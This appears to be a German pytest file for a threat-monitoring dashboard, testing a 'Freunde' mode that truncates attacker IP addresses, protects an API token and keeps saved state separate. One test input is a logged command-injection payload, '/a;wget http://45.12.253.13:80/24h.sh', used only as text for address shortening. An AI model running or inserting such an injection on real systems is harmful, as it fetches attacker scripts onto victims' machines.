    assert "telnet" not in d["arten"] and len(d["arten"]) == len(q.BIT) and "telnet" not in ch["arten"]
    assert sorted((e[8], e[6], e[7]) for e in d["live"]) == [
        ("2a02:1210:…", 0, 3), ("5.2.0.x", q.BIT["ssh"] | q.DAUERND, 0), ("5.3.0.x", q.BIT["ssh"], 0), ("5.4.0.x", 0, 3), ("7.7.7.x", 0, 3)]
    # Gekürzt, aber noch da: Scanner, gesperrte Netze, Texte von Angreifern
    assert ch["scanner"][0][8] == "5.1.1.x" and antworten["/api/land/RU"].json()["gesperrt"][0][0] == "80.1.1.x"
    assert {e[1] for e in strom["strom"]} == {"t"} and len(strom["strom"]) == 9 and not any(e[14] or e[17] for e in strom["strom"])
    texte = " ".join(e[13] for e in strom["strom"])
    assert "//45.12.253.x/x" in texte and "45%2E12%2E253%2Ex…" in texte and "[2a02:1210:…]/x" in texte
    assert d["trends"]["pfade"][0][0] == "/x/45.12.253.x/y" and d["trends"]["ssh"][0][0] == "2a02:1210:…"

    # Der eigene Stand übersteht einen Neustart, der volle liegt noch unberührt daneben
    assert (tmp_path / "stand/stand.json").read_bytes() == voller_stand
    netz.anfragen.clear()
    with freunde(abrufen=False) as web:
        danach = sauber(web)["/api/lage"].json()
    assert {**danach, "quellen": d["quellen"]} == d and netz.anfragen == []


def test_freunde_schaut_den_token_nicht_an(monkeypatch, tmp_path):
    datei = tmp_path / "cloudflare-token.txt"
    datei.write_text(TOKEN, "utf-8")
    monkeypatch.setattr(a, "TOKEN_DATEI", str(datei))
    monkeypatch.delenv("CLOUDFLARE_TOKEN", raising=False)
    assert a.radar_token() == TOKEN
    monkeypatch.setattr(a, "FREUNDE", True)
    monkeypatch.setattr(Path, "open", lambda *_, **__: pytest.fail("Token-Datei gelesen"))
    assert a.radar_token() is None
    monkeypatch.setenv("CLOUDFLARE_TOKEN", TOKEN)
    assert a.radar_token() is None and a.Lage(GeoErsatz(), radar=True).q_radar is None


def test_freunde_stand_bleibt_auch_der_vollen_version_fremd(netz, monkeypatch, tmp_path):
    monkeypatch.setattr(a, "ABLAGE", str(tmp_path))
    monkeypatch.setattr(a, "FREUNDE", True)
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_listen)
    lage.sichern()
    assert [p.name for p in tmp_path.iterdir()] == ["stand-freunde.json"]
    monkeypatch.setattr(a, "FREUNDE", False)
    for _ in range(2):  # weder unter seinem Namen noch umbenannt: Sonst fehlte der vollen Version eine Stunde lang dataplane.org
        voll = a.Lage(GeoErsatz())
        voll.wiederherstellen()
        assert inhalt(voll)["gesamt"] is None and voll.etags == {}
        shutil.copy(tmp_path / "stand-freunde.json", tmp_path / "stand.json")


def test_freunde_nachbarn_zaehlen_einzeln(netz, monkeypatch):
    """Gekürzt sehen zwei Angreifer aus demselben Netz gleich aus. Zählen soll die Seite trotzdem richtig."""
    netz.neu = {"": ["5.3.0.1", "5.3.0.2", "7.7.7.7"]}
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_live)
    lauf(netz, lage.hole_live)
    assert {len(e) for e in inhalt(lage)["live"]} == {9}  # die volle Version braucht keine Nummer
    monkeypatch.setattr(a, "FREUNDE", True)
    live = inhalt(lage)["live"]
    assert len(live) == 6 and {e[8] for e in live} == {"5.3.0.x", "7.7.7.x"}
    assert sorted(e[9] for e in live) == [0, 0, 1, 1, 2, 2] and len({(e[8], e[9]) for e in live}) == 3


@pytest.mark.parametrize("text,erwartet", [
    ("5.3.0.1", "5.3.0.x"), ("80.1.1.0/24", "80.1.1.x"), ("/a;wget http://45.12.253.13:80/24h.sh", "/a;wget http://45.12.253.x:80/24h.sh"),
    ("45%2e12%2E253%2e13", "45%2e12%2E253%2ex"), ("::ffff:45.12.253.13", "::ffff:45.12.253.x"),
    ("2a02:1210:4e5f::1", "2a02:1210:…"), ("2a02::1", "2a02::…"), ("2001:db8:1:2:3:4:5:6", "2001:db8:…"),
    ("%5B2A02%3A1210%3A%3A5%5D", "%5B2A02%3A1210:…%5D"),
    *((t, t) for t in ("Spreadsheet::ParseExcel", "CVE-2021-44228", "2026-12-18", "um 20:15:30", "WebLogic 10.3.6", "[47.37,8.54,5.3]", "/api/v1.2.3/x")),
])
def test_freunde_adressen_kuerzen(text, erwartet):
    assert q.ohne_adressen(text) == erwartet


@pytest.mark.parametrize("wert,erwartet", [("", False), ("0", False), (" Nein ", False), ("false", False), ("aus", False),
                                           ("1", True), ("ja", True), ("true", True), ("frunde", True)])
def test_freunde_schalter_im_zweifel_an(wert, erwartet):
    assert a.an(wert) is erwartet


def test_volle_version_ohne_freunde_zusatz(web):
    """Standard ist aus: Der Schalter ändert an der eigenen Version nichts."""
    assert not a.FREUNDE
    for pfad in ("/", "/api/lage", "/api/strom", "/gibtsnicht"):
        assert "x-robots-tag" not in web.get(pfad).headers
    assert {"ransomware", "radar", "heimat"} <= set(web.get("/api/lage").json()) and "sensor" in web.get("/api/strom").json()
    assert web.get("/api/lage").json()["arten"] == list(q.BIT) and len(a.app.state.aufgaben) == 9
    seite = web.get("/").text
    assert "Für Freunde" not in seite and 'href="https://dataplane.org/"' in seite and "Ransomware.live" in seite and "Dein Sensor" in seite
